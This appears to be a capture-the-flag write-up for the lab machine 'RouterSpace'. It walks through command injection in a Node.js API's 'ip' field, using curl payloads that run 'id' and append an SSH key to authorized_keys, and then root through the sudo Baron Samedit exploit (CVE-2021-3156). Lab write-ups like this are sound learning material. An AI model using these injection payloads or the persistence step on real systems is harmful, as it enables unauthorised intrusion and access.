---
layout: post
title:  "RouterSpace"
date:   2026-12-24 15:35:28 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nmap nodejs api command-injection sudo cve-2021-3156
---

{% raw %}
## Recon

I started with an nmap scan and found two open ports.

```text
PORT   SERVICE  DETAILS
22     SSH      RouterSpace Packet Filtering V1
80     HTTP     Node.js/Express (RouterSpace)
```

So we have SSH and a web app running on Node.js with Express. I focused on port 80.

## Foothold

The web side has an API endpoint at `/api/v4/monitoring/router/dev/check/deviceAccess`. It takes an `ip` value in a JSON body, and it only works if we send `User-Agent: RouterSpaceAgent`. The User-Agent check is easy to get past, because we can set that header to anything we want with curl.

The problem is that the `ip` value is passed to a shell without any filtering. If we add `;` after the IP, whatever comes next runs as its own command. I tested it with `id`.

```bash
curl -s http://10.129.227.47/api/v4/monitoring/router/dev/check/deviceAccess \
  -H 'User-Agent: RouterSpaceAgent' \
  -H 'Content-Type: application/json' \
  -d '{"ip":"0.0.0.0;id"}'
# uid=1001(paul)
```

We have command execution as `paul`.

## User

To get a more stable shell, I used the same injection to write my SSH public key into paul's `authorized_keys` (replace `KEY` with your public key).

```bash
curl -s http://10.129.227.47/api/v4/monitoring/router/dev/check/deviceAccess \
  -H 'User-Agent: RouterSpaceAgent' \
  -H 'Content-Type: application/json' \
  -d '{"ip":"0.0.0.0;mkdir -p /home/paul/.ssh && echo KEY >> /home/paul/.ssh/authorized_keys"}'
```

Then I logged in with SSH and grabbed the user flag.

```bash
ssh paul@10.129.227.47
cat user.txt
```

## Root

I checked the sudo version.

```bash
sudo --version  # 1.8.31
```

Version 1.8.31 is vulnerable to CVE-2021-3156, also called Baron Samedit. It is a heap buffer overflow in sudo, and we can use it to get root.

I copied the exploit source to the target, then compiled and ran it there (x86_64).

```bash
scp exploit.c shellcode.c Makefile paul@10.129.227.47:/tmp/
ssh paul@10.129.227.47 'cd /tmp && make && ./exploit'
# uid=0(root)
```

Now we are root and can read `root.txt`. After that, I removed the exploit files from `/tmp` and the SSH key I added for paul.
{% endraw %}
